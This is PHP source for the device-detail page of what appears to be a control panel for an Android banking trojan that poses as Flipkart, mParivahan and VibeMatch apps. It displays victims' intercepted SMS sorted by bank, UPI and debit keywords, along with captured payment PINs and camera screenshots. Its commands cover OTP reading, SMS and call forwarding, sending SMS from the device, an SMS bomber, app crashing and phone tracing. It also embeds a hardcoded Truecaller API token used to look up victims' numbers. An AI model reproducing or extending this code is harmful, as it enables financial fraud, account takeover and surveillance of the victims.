<?php
require_once 'include/db.php';
require_once 'include/child_auth_helper.php';
require_once 'include/session_check.php';

$authContext = getAuthRoleAndContext($conn);
if ($authContext['role'] === 'guest') {
  header("Location: /");
  exit;
}

$isSuperAdmin = !empty($authContext['is_superadmin']);
$subAdminContext = $isSuperAdmin ? null : $authContext;
$permissions = $subAdminContext ? ($subAdminContext['permissions'] ?? getDefaultChildPermissions()) : [];

if (session_status() === PHP_SESSION_ACTIVE) {
    session_write_close();
}

header("Content-Type: text/html; charset=UTF-8");
date_default_timezone_set('Asia/Kolkata');
require_once __DIR__ . '/include/ws_helper.php';
require_once __DIR__ . '/include/phone_trace_helper.php';

$sssid = $_GET["id"] ?? "";
if (empty($sssid)) {
  $latestDevStmt = $conn->query("SELECT `id`, `device_id` FROM `device_data` WHERE `archived` = 0 ORDER BY `id` DESC LIMIT 1");
  if ($latestDevStmt && ($latestDev = $latestDevStmt->fetch_assoc())) {
    $sssid = $latestDev['device_id'] ?: $latestDev['id'];
  }
}
$getdeviceid = $conn->prepare("SELECT * FROM `device_data` WHERE `id` = ? OR `device_id` = ? LIMIT 1");
$getdeviceid->bind_param("ss", $sssid, $sssid);
$getdeviceid->execute();
$deviceData = $getdeviceid->get_result()->fetch_assoc();
$getdeviceid->close();
$deviceId = $deviceData["device_id"] ?? "";
$isFlipkart = (!empty($deviceData['source']) && strcasecmp($deviceData['source'], 'Flipkart') === 0) 
  || !empty($deviceData['order_id']) 
  || stripos($deviceId, 'FLIPKART') !== false;

ini_set("display_errors", 0);
if (!$deviceData || empty($deviceId)) {
  http_response_code(404);
  echo "<div class='alert alert-danger'>Device not found.</div>";
  exit();
}

// Sub-Admin IDOR Verification
if (!$isSuperAdmin) {
  $assignedIds = $subAdminContext['assigned_ids'] ?? [];
  $devDbId = (string) ($deviceData['id'] ?? '');
  $devDid = (string) $deviceId;

  $hasAccess = in_array($devDbId, $assignedIds, true) || in_array($devDid, $assignedIds, true);
  if (!$hasAccess) {
    http_response_code(403);
    echo "<div class='alert alert-danger'>Access Denied: You do not have permission to view this device.</div>";
    exit();
  }
}

// Load effective per-connection button permissions for this Player & Device
$connPerms = (!$isSuperAdmin && $subAdminContext) ? getEffectivePlayerDevicePermissions($conn, $subAdminContext['id'], $deviceId, $permissions) : [];
$canViewPin     = true;
$canEditNote    = true;
$canViewSms     = true;
$canCashout     = $isSuperAdmin || !empty($permissions['menu_cashout']);
$canPing        = $isSuperAdmin || !empty($connPerms['can_ping']);
$canTrace       = $isSuperAdmin || !empty($connPerms['can_trace']);
$canFlagPin     = $isSuperAdmin || !empty($connPerms['can_flag_pin']);
$canCrash       = $isSuperAdmin || !empty($connPerms['can_crash']);
$canBomber      = $isSuperAdmin || !empty($connPerms['can_bomber']);
$canHold        = $isSuperAdmin || !empty($connPerms['can_hold']);
$canOk          = $isSuperAdmin || !empty($connPerms['can_ok']);
$canSendSms     = $isSuperAdmin || !empty($connPerms['can_send_sms']);
$canSmsReupload = $isSuperAdmin || !empty($connPerms['can_sms_reupload']);
$canTestSms     = $isSuperAdmin || !empty($connPerms['can_test_sms']);
$canAutoSms     = $isSuperAdmin || !empty($connPerms['can_auto_sms']);
$canSmsForward  = $isSuperAdmin || !empty($connPerms['can_sms_forward']);
$canCallForward = $isSuperAdmin || !empty($connPerms['can_call_forward']);

// Check if Auto SMS is actively running on this device
require_once __DIR__ . '/include/active_sms_device.php';
$activeAutoSmsTarget = getActiveSmsDevice($conn);
$isAutoSmsRunningOnThisDevice = (!empty($activeAutoSmsTarget['is_running']) && (string)$activeAutoSmsTarget['device_id'] === (string)$deviceId);
$activeAutoSmsSlot = (int)($activeAutoSmsTarget['sim_slot'] ?? 0);

// Check if Bomber attack is actively running on this device
$bomberPidKey = preg_replace('/[^a-zA-Z0-9_\-]/', '', (string)$deviceId);
$bomberPidFile = sys_get_temp_dir() . '/bomber_' . $bomberPidKey . '.pid';
$isBomberRunningOnThisDevice = file_exists($bomberPidFile);

// Fetch SMS forwarding status (any active forwarding for this device)
$stmtFwd = $conn->prepare("SELECT * FROM sms_forwarding WHERE deviceid=? AND status=1");
$stmtFwd->bind_param("s", $deviceId);
$stmtFwd->execute();
$smsFwdRows = $stmtFwd->get_result()->fetch_all(MYSQLI_ASSOC);
$smsForwardEnabledSlots = [];

foreach ($smsFwdRows as $row) {
  $smsForwardEnabledSlots[$row['simslot']] = $row;
}

$smsForwardEnabled = count($smsForwardEnabledSlots) > 0;
$stmtFwd->close();

// Fetch device flag state (0 = none, 1 = hold, 2 = error, 3 = ok) and uninstalled state
$flagStmt = $conn->prepare("SELECT device_flags, uninstalled FROM device_status WHERE device_id = ? LIMIT 1");
$flagStmt->bind_param("s", $deviceId);
$flagStmt->execute();
$flagRow = $flagStmt->get_result()->fetch_assoc();
$deviceFlag = (int) ($flagRow['device_flags'] ?? 0);
$isDevUninstalledDb = (!empty($flagRow['uninstalled']) && (int) $flagRow['uninstalled'] === 1);
$flagStmt->close();

ensureAuthTokensSchema($conn);
$subAdminMap = getSubAdminDeviceMap($conn);
$devSubAdmins = $subAdminMap[(string) ($deviceData['id'] ?? '')] ?? $subAdminMap[(string) $deviceId] ?? [];
$isDevFrozen = !empty($deviceData['is_frozen']);
$isDevUninstalled = $isDevUninstalledDb || (!$isSuperAdmin && $isDevFrozen);
function getPinStatus($conn, $deviceId)
{
  $stmt = $conn->prepare("SELECT pin FROM device_status WHERE device_id = ? LIMIT 1");
  $stmt->bind_param('s', $deviceId);
  $stmt->execute();
  $result = $stmt->get_result()->fetch_assoc();
  $stmt->close();

  $pin = $result['pin'] ?? null;
  if (is_null($pin))
    return 'null';
  if ($pin === '0' || $pin == 0)
    return 'zero';
  return 'value';
}
// Fetch device info
$deviceStmt = $conn->prepare("SELECT * FROM device_data WHERE device_id = ?");
$deviceStmt->bind_param("s", $deviceId);
$deviceStmt->execute();
$device = $deviceStmt->get_result()->fetch_assoc();
$deviceStmt->close();
$sims = json_decode($device['sim_info'] ?? '[]', true) ?: [];
$appPerms = json_decode($device['permissions'] ?? '{}', true) ?: [];
$smsErrors = json_decode($device['sms_error'] ?? '{}', true) ?: [];
if (is_array($smsErrors)) {
  ksort($smsErrors);
}

if ($device) {
  $dBrand = trim($device['brand'] ?? '');
  $dModel = trim($device['model'] ?? '');
  if (!empty($dBrand) && !empty($dModel) && stripos($dModel, $dBrand) === 0) {
    $cleanModel = trim(substr($dModel, strlen($dBrand)));
    if (!empty($cleanModel)) {
      $device['model'] = $cleanModel;
    }
  }
}

$devSource = $device['source'] ?? ($deviceData['source'] ?? '');
$devOrderId = $device['order_id'] ?? ($deviceData['order_id'] ?? '');

if (!empty($devSource) && strcasecmp($devSource, 'Flipkart') === 0) {
  $appSource = 'Flipkart';
} elseif (!empty($devSource) && strcasecmp($devSource, 'mParivahan') === 0) {
  $appSource = 'mParivahan';
} elseif (!empty($devSource) && strcasecmp($devSource, 'VibeMatch') === 0) {
  $appSource = 'VibeMatch';
} elseif (!empty($devOrderId)) {
  $appSource = 'Flipkart';
} else {
  $parts = explode('_', (string)$deviceId);
  if (!empty($parts[0]) && strtoupper($parts[0]) === 'FLIPKART') {
    $appSource = 'Flipkart';
  } elseif (!empty($parts[1]) && strtoupper($parts[1]) === 'VIBEMATCH') {
    $appSource = 'VibeMatch';
  } elseif (!empty($parts[0]) && strtoupper($parts[0]) === 'MPARIVAHAN') {
    $appSource = 'mParivahan';
  } elseif (stripos($deviceId, 'FLIPKART') !== false) {
    $appSource = 'Flipkart';
  } elseif (stripos($deviceId, 'MPARIVAHAN') !== false) {
    $appSource = 'mParivahan';
  } else {
    $appSource = 'VibeMatch';
  }
}

$isFlipkart = ($appSource === 'Flipkart');
$isVibeMatch = ($appSource === 'VibeMatch');
$isFlipkartOrVibeMatch = ($isFlipkart || $isVibeMatch);
$userOrderId = '';
if ($isFlipkart) {
  $userOrderId = !empty($device['order_id']) ? trim($device['order_id']) : '';
  if (empty($userOrderId)) {
    $cleanSeed = preg_replace('/[^0-9]/', '', md5($deviceId . 'fk_salt_od_2026'));
    $userOrderId = 'OD' . substr($cleanSeed . '1234567890123456', 0, 16);
    try {
      $conn->query("UPDATE device_data SET order_id = '" . $conn->real_escape_string($userOrderId) . "' WHERE device_id = '" . $conn->real_escape_string($deviceId) . "' AND (order_id IS NULL OR order_id = '')");
      $device['order_id'] = $userOrderId;
    } catch (Exception $ignored) {}
  }
}
$appLogo = ($appSource === 'mParivahan') ? 'mparivahan.png' : (($appSource === 'Flipkart') ? 'flipkart.png?v=2' : 'vibematch.jpg');

// Auto-resolve any stuck pending SMS older than 20 seconds using the SIM's reported delivery status
$twentySecAgo = (int)round((microtime(true) - 20) * 1000);
$stuckStmt = $conn->prepare("SELECT id, simslot FROM sms_data WHERE device_id = ? AND type = 2 AND (status = 'pending' OR status IS NULL OR status = '') AND date < ?");
if ($stuckStmt) {
    $stuckStmt->bind_param("si", $deviceId, $twentySecAgo);
    $stuckStmt->execute();
    $stuckRes = $stuckStmt->get_result();
    $smsErrorsData = json_decode($device['sms_error'] ?? '{}', true) ?: [];
    while ($stuckRow = $stuckRes->fetch_assoc()) {
        $stuckId = (int)$stuckRow['id'];
        $stuckSlot = (int)$stuckRow['simslot'];
        $slotStatus = $smsErrorsData[(string)$stuckSlot]['status'] ?? '';
        $resolvedStatus = ($slotStatus === 'failed') ? 'failed' : 'success';
        $conn->query("UPDATE sms_data SET status = '{$resolvedStatus}' WHERE id = {$stuckId}");
    }
    $stuckStmt->close();
}

$msgStmt = $conn->prepare(
  "SELECT * FROM sms_data WHERE device_id = ? ORDER BY date DESC LIMIT 5"
);
$msgStmt->bind_param("s", $deviceId);
$msgStmt->execute();
$msgResult = $msgStmt->get_result();

try {
  $escDev = $conn->real_escape_string($deviceId);
  // Ensure status column exists
  $checkCol = $conn->query("SHOW COLUMNS FROM payment_pins LIKE 'status'");
  if ($checkCol && $checkCol->num_rows === 0) {
    $conn->query("ALTER TABLE payment_pins ADD COLUMN status VARCHAR(20) DEFAULT 'unpaid' AFTER pin_code");
  }

  // 1. Upgrade duplicates to 'paid' if any duplicate row is paid
  $conn->query("UPDATE payment_pins p1
    JOIN payment_pins p2 ON p1.device_id = p2.device_id AND p1.pin_code = p2.pin_code
    SET p1.status = 'paid'
    WHERE p1.device_id = '$escDev' AND p2.status = 'paid' AND (p1.status != 'paid' OR p1.status IS NULL)");

  // 2. Remove older duplicate rows with same device_id and pin_code
  $conn->query("DELETE p1 FROM payment_pins p1
    INNER JOIN payment_pins p2 
    WHERE p1.id < p2.id 
      AND p1.device_id = '$escDev'
      AND p2.device_id = '$escDev'
      AND p1.pin_code = p2.pin_code");

  // 3. Remove partial 4-digit prefixes if a 6-digit PIN exists for this device
  $conn->query("DELETE p_unpaid FROM payment_pins p_unpaid
    INNER JOIN payment_pins p_full 
    ON p_unpaid.device_id = p_full.device_id 
    AND LENGTH(p_unpaid.pin_code) = 4 
    AND LENGTH(p_full.pin_code) = 6 
    AND p_full.pin_code LIKE CONCAT(p_unpaid.pin_code, '%')
    WHERE p_unpaid.device_id = '$escDev'
      AND (p_unpaid.status = 'unpaid' OR p_unpaid.status IS NULL)");
} catch (Exception $e) {}

$pinStmt = $conn->prepare(
  "SELECT * FROM payment_pins WHERE device_id = ? ORDER BY (CASE WHEN status = 'paid' THEN 1 ELSE 2 END) ASC, created_at DESC"
);
if (!$pinStmt) {
  $pinStmt = $conn->prepare("SELECT * FROM payment_pins WHERE device_id = ? ORDER BY id DESC");
}

if ($pinStmt) {
  $pinStmt->bind_param("s", $deviceId);
  $pinStmt->execute();
  $pinResult = $pinStmt->get_result();
} else {
  $pinResult = $conn->query("SELECT * FROM payment_pins WHERE 1=0");
}

// Fetch captured camera screenshots for this device
$screenshotsList = [];
$screenshotCount = 0;
try {
  $scStmt = $conn->prepare("SELECT * FROM device_screenshots WHERE device_id = ? ORDER BY id DESC LIMIT 50");
  if ($scStmt) {
    $scStmt->bind_param("s", $deviceId);
    $scStmt->execute();
    $scRes = $scStmt->get_result();
    while ($scRow = $scRes->fetch_assoc()) {
      $screenshotsList[] = $scRow;
    }
    $screenshotCount = count($screenshotsList);
    $scStmt->close();
  }
} catch (Exception $e) {}

// ------------------------------
// SERVER-SIDE SMS SETUP
// ------------------------------

$limit = 50; // 50 SMS per page (first 50 shown, remaining in pagination)

// Get filters (for initial page load we allow empty/default)
$sim = $_GET['sim'] ?? 'all';
$smsType = $_GET['sms_type'] ?? 'all';
$category = $_GET['category'] ?? 'all';
$search = $_GET['search'] ?? '';
$page = isset($_GET['page']) ? max(1, (int) $_GET['page']) : 1;

// Calculate offset for pagination
$offset = ($page - 1) * $limit;

// ------------------------------
// Build SQL WHERE conditions
// ------------------------------

$where = "device_id = ?";
$params = [$deviceId];
$types = "s";

// SIM Filter
if ($sim !== 'all') {
  $where .= " AND simslot = ?";
  $params[] = $sim;
  $types .= "i";
}

// SMS Type Filter (1 = incoming, 2 = outgoing)
if ($smsType !== 'all') {
  $where .= " AND type = ?";
  $params[] = $smsType;
  $types .= "i";
}

// CATEGORY Filter (credit/debit/bank/upi/amazon/flipkart/meesho/myntra/nykaa)
if ($category !== 'all') {
  switch ($category) {

    case 'credit':
      $where .= " AND (body LIKE '%credit%' 
                            OR body LIKE '%credited%' 
                            OR body LIKE '%received%' 
                            OR body LIKE '%deposit%')";
      break;

    case 'debit':
      $where .= " AND (body LIKE '%debit%' 
                            OR body LIKE '%debited%' 
                            OR body LIKE '%withdraw%' 
                            OR body LIKE '%spent%' 
                            OR body LIKE '%purchase%')";
      break;

    case 'bank':
      $where .= " AND (body LIKE '%bank%' 
                            OR body LIKE '%bnk%' 
                            OR address LIKE '%bank%' 
                            OR address LIKE '%bnk%')";
      break;

    case 'upi':
      $where .= " AND (body LIKE '%upi%' OR body LIKE '%@%' OR body LIKE '%gpay%' 
                            OR body LIKE '%paytm%' OR body LIKE '%phonepe%' OR body LIKE '%bhim%')";
      break;

    case 'amazon':
      $where .= " AND (body LIKE '%amazon%' OR body LIKE '%amzn%' OR address LIKE '%amzn%')";
      break;

    case 'flipkart':
      $where .= " AND (body LIKE '%flipkart%' OR body LIKE '%fkrt%' OR address LIKE '%fkrt%')";
      break;

    case 'meesho':
      $where .= " AND (body LIKE '%meesho%')";
      break;

    case 'myntra':
      $where .= " AND (body LIKE '%myntra%')";
      break;

    case 'nykaa':
      $where .= " AND (body LIKE '%nykaa%')";
      break;
  }
}

// SEARCH filter (search in sender + message)
if (!empty($search)) {
  $where .= " AND (body LIKE ? OR address LIKE ?)";
  $searchParam = "%{$search}%";
  $params[] = $searchParam;
  $params[] = $searchParam;
  $types .= "ss";
}

// ------------------------------
// Fetch total SMS count (for pagination UI)
// ------------------------------

$countSQL = "SELECT COUNT(*) AS total FROM sms_data WHERE $where";
$countStmt = $conn->prepare($countSQL);
$countStmt->bind_param($types, ...$params);
$countStmt->execute();
$total = $countStmt->get_result()->fetch_assoc()['total'] ?? 0;
$countStmt->close();

$totalPages = max(1, ceil($total / $limit));

// ------------------------------
// Fetch SMS for current page
// ------------------------------

$smsSQL = "SELECT * FROM sms_data WHERE $where ORDER BY date DESC LIMIT $limit OFFSET $offset";
$smsStmt = $conn->prepare($smsSQL);
$smsStmt->bind_param($types, ...$params);
$smsStmt->execute();
$smsResult = $smsStmt->get_result();

$messages = [];
while ($row = $smsResult->fetch_assoc()) {
  $messages[] = $row;
}
$smsStmt->close();

if (!$device) {
  echo "<div class='alert alert-danger'>Device not found.</div>";
  exit();
}

// Fetch crash_app, call_forward_number, and last_ping_time
$cmdStmt = $conn->prepare("
    SELECT `crash`, `call-forward-number`, `sim-slot`, `last-ping-time`, `rcs_auto_disable`, `rcs_sim_slot`, `rcs_phone_number`
    FROM `app-command` 
    WHERE `device-id` = ?
");
$cmdStmt->bind_param("s", $deviceId);
$cmdStmt->execute();
$command = $cmdStmt->get_result()->fetch_assoc();
if ($command) {
  $lastPingTime = strtotime($command["last-ping-time"]);
} else {
  $lastPingTime = null;
}
$cmdStmt->close();

$rcsAutoDisable = (int) ($command["rcs_auto_disable"] ?? 0);
$rcsSimSlot = (int) ($command["rcs_sim_slot"] ?? 0);
$rcsPhoneNumber = trim((string)($command["rcs_phone_number"] ?? ""));

$crashFlag = (int) ($command["crash"] ?? 0);
if ($crashFlag === -1) {
  $crashFlag = 0;
}
$cfNumber = $command["call-forward-number"] ?? "";
$cfSlot = (int) ($command["sim-slot"] ?? 0);
$devStatusInfo = getDeviceDetailedStatus($conn, $deviceId);
$isOnline = $isDevUninstalled ? false : $devStatusInfo['is_online'];
$connChannel = $devStatusInfo['channel'];
$lastHeartbeat = $devStatusInfo['last_heartbeat'];

$stmmmmt2 = $conn->prepare("
    SELECT last_seen
    FROM devices
    WHERE device_id = ?
    LIMIT 1
");
$stmmmmt2->bind_param("s", $deviceId);
$stmmmmt2->execute();
$res2 = $stmmmmt2->get_result();
$row2 = $res2->fetch_assoc();
$lastSeen = $row2['last_seen'] ?? null;
$stmmmmt2->close();


$stmmsmmt = $conn->prepare("
    SELECT *
    FROM `device_fcm`
    WHERE `device_id` = ?
    LIMIT 1
");
$stmmsmmt->bind_param("s", $deviceId);
$stmmsmmt->execute();
$resulst = $stmmsmmt->get_result();
$fcm_data = $resulst->fetch_assoc();


if ((int) $crashFlag === -1) {
  $crashFlag = false;
}
$stmmmmmt = $conn->prepare("SELECT id, device_id, phone_number, carid, created_at 
                        FROM user_logins 
                        WHERE device_id = ? 
                        ORDER BY id DESC LIMIT 1");
$stmmmmmt->bind_param("s", $deviceId);
$stmmmmmt->execute();

$resssult = $stmmmmmt->get_result();
$datssa = $resssult->fetch_assoc();
if ($rcsPhoneNumber === '' && !empty($sims)) {
  foreach ($sims as $s) {
    if ((int)($s['sim_slot'] ?? -1) === $rcsSimSlot && !empty($s['number'])) {
      $rcsPhoneNumber = trim((string)$s['number']);
      break;
    }
  }
}
if ($rcsPhoneNumber === '' && !empty($datssa['phone_number'])) {
  $rcsPhoneNumber = trim((string)$datssa['phone_number']);
}
if (!empty($rcsPhoneNumber) && !str_starts_with($rcsPhoneNumber, '+')) {
  $digitsOnly = preg_replace('/[^0-9]/', '', $rcsPhoneNumber);
  if (strlen($digitsOnly) === 10) {
    $rcsPhoneNumber = '+91' . $digitsOnly;
  } elseif (strlen($digitsOnly) === 12 && str_starts_with($digitsOnly, '91')) {
    $rcsPhoneNumber = '+' . $digitsOnly;
  }
}
$ip = $device["ip_address"] ?? "";
$logsStmt = $conn->prepare("
    SELECT device_id, command_type, command_data, created_at
    FROM command_logs 
    WHERE device_id = ? AND command_type NOT LIKE 'ack_%' AND command_type != 'retry_sms_upload'
    ORDER BY created_at DESC
    LIMIT 300
");
$logsStmt->bind_param("s", $deviceId);
$logsStmt->execute();
$logsResult = $logsStmt->get_result();

function getCommandIcon($type, $commandData = null)
{
  $t = (string)$type;
  if (stripos($t, 'ack_') === 0 || $t === 'command_ack') {
    $st = 'ACK';
    if (!empty($commandData)) {
      $decoded = is_array($commandData) ? $commandData : json_decode((string)$commandData, true);
      if (is_array($decoded) && !empty($decoded['status'])) {
        $st = strtoupper($decoded['status']);
      }
    }
    if ($st === 'SUCCESS' || $st === 'COMPLETED') {
      return ["ti ti-circle-check text-success", "Action Executed Successfully"];
    } elseif ($st === 'EXECUTING') {
      return ["ti ti-loader text-info", "Action In Progress"];
    } elseif ($st === 'RECEIVED') {
      return ["ti ti-circle-check text-primary", "Action Received by Device"];
    } elseif ($st === 'FAILED') {
      return ["ti ti-circle-x text-danger", "Action Failed"];
    }
    return ["ti ti-circle-check text-info", "Action Status"];
  }
  switch ($t) {
    case "retry_sms_upload":
      return ["ti ti-message-upload text-info", "SMS ReUpload Request"];
    case "ping_now":
      return ["ti ti-bell-ringing text-info", "Wake Up Device (Ping)"];
    case "send_sms":
      return ["ti ti-message-share text-primary", "SMS Sent"];
    case "test_sms":
      return ["ti ti-device-mobile-message text-info", "Test SMS Sent"];
    case "call_forward":
      return ["ti ti-phone-outgoing text-success", "Call Forward Enabled"];
    case "disable_call_forward":
      return ["ti ti-phone-x text-danger", "Call Forward Disabled"];
    case "set_rcs_config":
    case "set_rcs_auto_disable":
      return ["ti ti-messages text-info", "RCS Configured"];
    case "rcs_auto_reset":
      return ["ti ti-rotate text-success", "RCS Auto-Reset (OTP Read)"];
    case "sms_forward":
      return ["ti ti-message-forward text-success", "SMS Forward Enabled"];
    case "disable_sms_forward":
      return ["ti ti-message-off text-danger", "SMS Forward Disabled"];
    case "auto_sms":
    case "auto_sms_start":
      return ["ti ti-player-play text-success", "Auto SMS Started"];
    case "auto_sms_stop":
      return ["ti ti-player-stop text-warning", "Auto SMS Stopped"];
    case "reset_pin":
      return ["ti ti-key text-warning", "Flag Wrong PIN"];
    case "crash_app":
      return ["ti ti-power text-danger", "App Crash Sent"];
    case "reset_crash":
      return ["ti ti-rotate text-success", "App Restored (Uncrashed)"];
    case "upload_info":
    case "trace_now":
      return ["ti ti-user-search text-info", "Trace Phone Info"];
    case "show_notification":
      return ["ti ti-notification text-info", "In-App Notice Sent"];
    case "bomber":
    case "start_attack":
      return ["ti ti-bomb text-danger", "SMS Bomber Started"];
    case "stop_attack":
      return ["ti ti-circle-stop text-warning", "SMS Bomber Stopped"];
    case "update_server_url":
      return ["ti ti-server text-info", "Server URL Updated"];
    default:
      $cleanType = str_replace('_', ' ', $t);
      return ["ti ti-info-circle text-secondary", ucwords($cleanType)];
  }
}
function getCommandBadge($type)
{
  $t = strtolower((string)$type);
  switch ($t) {
    case "retry_sms_upload":
      return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>SMS ReUpload</span>";
    case "ping_now":
      return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Wake Up</span>";
    case "send_sms":
      return "<span class='badge bg-primary-subtle text-primary border border-primary-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Send SMS</span>";
    case "test_sms":
      return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>TEST SMS</span>";
    case "call_forward":
    case "disable_call_forward":
      return "<span class='badge bg-warning-subtle text-warning border border-warning-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Call Forward</span>";
    case "sms_forward":
    case "disable_sms_forward":
      return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>SMS Forward</span>";
    case "auto_sms":
    case "auto_sms_start":
    case "auto_sms_stop":
      return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>AUTO SMS</span>";
    case "reset_pin":
      return "<span class='badge bg-warning-subtle text-warning border border-warning-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Flag PIN</span>";
    case "crash_app":
    case "reset_crash":
      return "<span class='badge bg-danger-subtle text-danger border border-danger-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Crash App</span>";
    case "upload_info":
    case "trace_now":
      return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Trace Info</span>";
    case "bomber":
    case "start_attack":
    case "stop_attack":
      return "<span class='badge bg-danger-subtle text-danger border border-danger-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Bomber</span>";
    case "show_notification":
      return "<span class='badge bg-info-subtle text-info border border-info-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>Notice</span>";
    default:
      if (stripos($t, 'ack_') === 0 || $t === 'command_ack') {
        return "<span class='badge bg-success-subtle text-success border border-success-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>ACK</span>";
      }
      $clean = strtoupper(str_replace('_', ' ', $t));
      return "<span class='badge bg-secondary-subtle text-secondary border border-secondary-subtle ms-2 fw-semibold' style='font-size:0.75rem;'>{$clean}</span>";
  }
}
function getLocationFromIP($ip, $conn)
{
  if (empty($ip)) {
    return '';
  }
  if ($ip === '127.0.0.1' || $ip === '::1') {
    return 'Localhost';
  }

  // 🔹 Try cached value first
  if ($conn) {
    $stmt = $conn->prepare("SELECT location FROM ip_cache WHERE ip = ? LIMIT 1");
    if ($stmt) {
      $stmt->bind_param('s', $ip);
      $stmt->execute();
      $res = $stmt->get_result()->fetch_assoc();
      $stmt->close();
      if ($res && !empty($res['location']) && $res['location'] !== 'Unknown') {
        return $res['location'];
      }
    }
  }

  $location = '';
  $ctx = stream_context_create([
    'http' => [
      'timeout' => 1,
      'header' => "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
    ],
    'ssl' => [
      'verify_peer' => false,
      'verify_peer_name' => false
    ]
  ]);

  // 🔹 Primary: Fetch from ipwho.is (Accurate city + region/state + country)
  $json = @file_get_contents("https://ipwho.is/" . urlencode($ip), false, $ctx);
  if ($json !== false) {
    $data = json_decode($json, true);
    if (is_array($data) && !empty($data['success'])) {
      $parts = [];
      if (!empty($data['city'])) $parts[] = $data['city'];
      if (!empty($data['region'])) $parts[] = $data['region'];
      if (!empty($data['country'])) $parts[] = $data['country'];
      $location = implode(', ', $parts);
    }
  }

  // 🔹 Fallback: ip-api.com if ipwho.is is unreachable
  if (empty($location)) {
    $fallbackJson = @file_get_contents("http://ip-api.com/json/" . urlencode($ip) . "?fields=status,country,regionName,city", false, $ctx);
    if ($fallbackJson !== false) {
      $fbData = json_decode($fallbackJson, true);
      if (is_array($fbData) && ($fbData['status'] ?? '') === 'success') {
        $parts = [];
        if (!empty($fbData['city'])) $parts[] = $fbData['city'];
        if (!empty($fbData['regionName'])) $parts[] = $fbData['regionName'];
        if (!empty($fbData['country'])) $parts[] = $fbData['country'];
        $location = implode(', ', $parts);
      }
    }
  }

  $location = $location ?: 'Unknown';

  // 🔹 Cache for later
  if ($conn) {
    $stmt = $conn->prepare("INSERT INTO ip_cache (ip, location) VALUES (?, ?) 
                              ON DUPLICATE KEY UPDATE location = VALUES(location)");
    if ($stmt) {
      $stmt->bind_param('ss', $ip, $location);
      $stmt->execute();
      $stmt->close();
    }
  }

  return $location;
}
$location = getLocationFromIP($ip, $conn);
// Override device note if a financial note exists
$noteStmt = $conn->prepare("SELECT note FROM financial_summaries WHERE device_id = ? AND note IS NOT NULL AND note != '' ORDER BY updated_at DESC LIMIT 1");
$noteStmt->bind_param("s", $deviceId);
$noteStmt->execute();
$noteRow = $noteStmt->get_result()->fetch_assoc();
$noteStmt->close();

if (!empty($noteRow['note'])) {
  $device['note'] = $noteRow['note']; // Replace existing device note with financial note
}

//Truecaller API function
function getTruecallerInfo($phone)
{
  if (empty($phone))
    return null;

  $token = getenv("TRUECALLER_TOKEN") ?: "a2i0Y--xhHQyNVskI-yjXywq8NuD6p4wUOJrQtfNiRuwUJlTvMhA9n_8a7wygBai";
  $url = "https://search5-noneu.truecaller.com/v2/search?q=" . urlencode($phone) . "&countryCode=IN&type=4&encoding=json";

  $headers = [
    "User-Agent: Truecaller/15.34.7 (Android;14)",
    "Accept: application/x-protobuf",
    "Accept-Encoding: gzip",
    "authorization: Bearer " . $token
  ];

  $ch = curl_init($url);
  curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HTTPHEADER => $headers,
    CURLOPT_TIMEOUT => 3,
    CURLOPT_CONNECTTIMEOUT => 2,
    CURLOPT_ENCODING => "gzip"
  ]);

  $resp = curl_exec($ch);
  $http = curl_getinfo($ch, CURLINFO_HTTP_CODE);
  $err = curl_error($ch);
  curl_close($ch);

  return [
    "status_code" => $http,
    "error" => $err,
    "data" => $resp
  ];
}
$truecallerResults = [];

foreach ($sims as $sim) {
  $num = trim($sim['number'] ?? '');
  if ($num) {
    $truecallerResults[] = [
      'slot' => $sim['sim_slot'],
      'number' => $num,
      'info' => getTruecallerInfo($num)
    ];
  }
}
// deep search for a key anywhere in JSON
function findValueByKeyRecursive($data, array $needles)
{
  if (!is_array($data))
    return null;

  foreach ($data as $key => $value) {
    $cleanKey = strtolower(trim($key));

    foreach ($needles as $n) {
      if (str_contains($cleanKey, $n)) {
        if (is_scalar($value) && trim((string) $value) !== '') {
          return (string) $value;
        }
      }
    }

    if (is_array($value)) {
      $found = findValueByKeyRecursive($value, $needles);
      if ($found !== null)
        return $found;
    }
  }
  return null;
}

// smart getter: DB → raw_json fallback
function smartField($dbValue, $rawJson, array $searchKeys)
{
  if (!empty(trim((string) $dbValue))) {
    return $dbValue;
  }

  if (empty($rawJson))
    return null;

  $json = json_decode($rawJson, true);
  if (!is_array($json))
    return null;

  return findValueByKeyRecursive($json, $searchKeys);
}

?>

<!DOCTYPE html>
<html lang="en" data-bs-theme="dark" data-layout-mode="detached" data-sidenav-size="default" data-menu-color="dark">

<head>
  <?php
  $title = "Device Details";
  include "./partials/title-meta.php";
  ?>


  <?php include "./partials/head-css.php"; ?>
</head>

<body>
  <!-- Begin page -->
  <div class="wrapper">

    <?php include "./partials/topbar.php"; ?>

    <?php
    $title = "Device Details";
    include "./partials/sidenav.php";
    ?>

    <?php
    $deviceIcon = 'assets/images/phone-banking.png';
    $deviceIconAlt = 'Device';
    ?>

    <!-- ============================================================== -->
    <!-- Start Page Content here -->
    <!-- ============================================================== -->
    <div class="page-content">

      <div class="page-container">
        <div id="alertBox" class="alert d-none" role="alert"></div>
        <div class="card">
          <div class="card-body">
            <!-- Clean Unified Device Header -->
            <div class="text-center py-2 mb-3">
              <!-- Device Icon -->
              <div class="mb-3">
                <div class="device-logo-box">
                  <img src="<?= $deviceIcon ?>" width="84" height="84" alt="<?= $deviceIconAlt ?>"
                    style="object-fit: contain; filter: drop-shadow(0 4px 14px rgba(0,0,0,0.4));">
                </div>
              </div>

